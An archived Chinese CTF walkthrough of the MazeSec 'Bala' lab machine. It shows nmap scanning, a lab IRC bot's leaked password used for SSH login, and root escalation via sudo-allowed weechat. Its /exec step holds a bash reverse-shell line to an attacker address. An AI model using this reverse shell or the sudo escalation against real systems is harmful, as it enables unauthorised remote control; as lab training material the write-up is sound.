---
title: Bala[MazeSec]
author: aristore
blog_name: Home | Aristore
blog_url: https://www.aristore.top/
source_url: https://www.aristore.top/posts/PenTest_MazeSec_Bala
published_at: '2026-12-29'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags: []
summary: 利用InspIRCd服务获取IRC机器人密码，SSH登录后通过sudo授权的weechat客户端执行反弹shell实现提权。
license: 版权归原作者所有
content_hash: sha256:4dfe5ae920d1c18728e6338444371b147ff2d9fa1a49cb719fc54d79c53c73cc
---

> **原文标题**：Bala[MazeSec]
> **作者 / 博客**：aristore（[Home | Aristore](https://www.aristore.top/)）
> **原文链接**：<https://www.aristore.top/posts/PenTest_MazeSec_Bala>
> **发布日期**：2026-12-29 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 信息收集

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# arp-scan -l | grep PCS
3192.168.12.142  08:00:27:64:30:cb       PCS Systemtechnik GmbH
4
5┌──(root㉿kali)-[~]
6└─# IP=192.168.12.142
7
```

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# nmap -sV -sC -A $IP -Pn
3Starting Nmap 7.95 ( https://nmap.org ) at 2025-11-07 21:10 CST
4Nmap scan report for 192.168.12.142
5Host is up (0.00059s latency).
6Not shown: 997 closed tcp ports (reset)
7PORT     STATE SERVICE VERSION
822/tcp   open  ssh     OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
9| ssh-hostkey:
10|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
11|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
12|_  256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
1380/tcp   open  http    Apache httpd 2.4.62 ((Debian))
14|_http-server-header: Apache/2.4.62 (Debian)
15|_http-title: IRC\xE9\x80\x9A\xE4\xBF\xA1\xE5\x8D\x8F\xE8\xAE\xAE - \xE6\x9A\x97\xE9\xBB\x91\xE4\xB8\xBB\xE9\xA2\x98
166667/tcp open  irc
17| irc-info:
18|   users: 2
19|   servers: 1
20|   chans: 4
21|   lusers: 2
22|   lservers: 0
23|   server: irc.local
24|   version: InspIRCd-3. irc.local
25|   source ident: nmap
26|   source host: 192.168.12.55
27|_  error: Closing link: (nmap@192.168.12.55) [Client exited]
28MAC Address: 08:00:27:64:30:CB (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
29Device type: general purpose|router
30Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
31OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
32OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
33Network Distance: 1 hop
34Service Info: Host: irc.local; OS: Linux; CPE: cpe:/o:linux:linux_kernel
35
36TRACEROUTE
37HOP RTT     ADDRESS
381   0.58 ms 192.168.12.142
39
40OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
41Nmap done: 1 IP address (1 host up) scanned in 17.02 seconds
```

6667 端口开了个 InspIRCd 服务，用 [HexChat](https://portableapps.com/apps/internet/hexchat-portable) 连接：

![PenTest_MazeSec_Bala-1](./images/01.webp)

![PenTest_MazeSec_Bala-2](./images/02.webp)

像这样设置好之后 `Connect` 就行

![PenTest_MazeSec_Bala-3](./images/03.webp)

在弹出的窗口中勾选 `Open the channel list.` 看看有哪些频道

![PenTest_MazeSec_Bala-4](./images/04.webp)

然后逐个加入看看

刚登进来拿到这些信息：

![PenTest_MazeSec_Bala-5](./images/05.webp)

然后在左边四个频道逐个查看，发现每个频道的管理员都是 `bala`，和 `bala` 私聊：

text

```
1<root> 111
2<bala> 未知命令，可用命令: getpassword, help, info
3<root> getpassword
4<bala> 密码: ai01ClGAXoYpeevwNMS1
5<bala> 此密码为敏感信息，请妥善保管
6<root> help
7<bala> 可用命令:
8<bala> getpassword - 获取密码
9<bala> help - 显示帮助
10<bala> info - 机器人信息
11* DCC CHAT '' to bala timed out, aborting.
12<root> info
13<bala> Simple IRC Bot v2.0
14<bala> 功能: 密码管理、频道通信
```

密码猜测是 SSH 的密钥，刚登进来时拿到的 `fzer` 很可疑，猜测是用户名，尝试登录：

cmd

```cmd
1┌──(root㉿kali)-[~]
2└─# ssh fzer@$IP
3The authenticity of host '192.168.12.142 (192.168.12.142)' can't be established.
4ED25519 key fingerprint is SHA256:O2iH79i8PgOwV/Kp8ekTYyGMG8iHT+YlWuYC85SbWSQ.
5This host key is known by the following other names/addresses:
6    ~/.ssh/known_hosts:2: [hashed name]
7    ~/.ssh/known_hosts:4: [hashed name]
8    ~/.ssh/known_hosts:5: [hashed name]
9    ~/.ssh/known_hosts:12: [hashed name]
10    ~/.ssh/known_hosts:13: [hashed name]
11Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
12Warning: Permanently added '192.168.12.142' (ED25519) to the list of known hosts.
13fzer@192.168.12.142's password:
14Linux Bala 4.19.0-27-amd64 #1 SMP Debian 4.19.316-1 (2024-06-25) x86_64
15
16The programs included with the Debian GNU/Linux system are free software;
17the exact distribution terms for each program are described in the
18individual files in /usr/share/doc/*/copyright.
19
20Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
21permitted by applicable law.
22Last login: Fri Nov  7 11:31:34 2025 from 192.168.12.55
23fzer@Bala:~$ id
24uid=1000(fzer) gid=1000(fzer) groups=1000(fzer)
```

# 提权

列出当前用户允许通过 sudo 执行的命令

cmd

```cmd
1fzer@Bala:~$ sudo -l
2[sudo] password for fzer:
3Matching Defaults entries for fzer on Bala:
4    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin
5
6User fzer may run the following commands on Bala:
7    (ALL) PASSWD: /usr/bin/weechat
```

`weechat` 是一个命令行界面的 IRC 客户端，用 `sudo /usr/bin/weechat` 进入

![PenTest_MazeSec_Bala-6](./images/06.webp)

运行 `/exec -o /bin/bash` 没回显，试试看反弹 shell

text

```
1/exec bash -c 'bash -i >& /dev/tcp/192.168.12.55/4444 0>&1'
```

成功拿到 root shell

![PenTest_MazeSec_Bala-7](./images/07.webp)
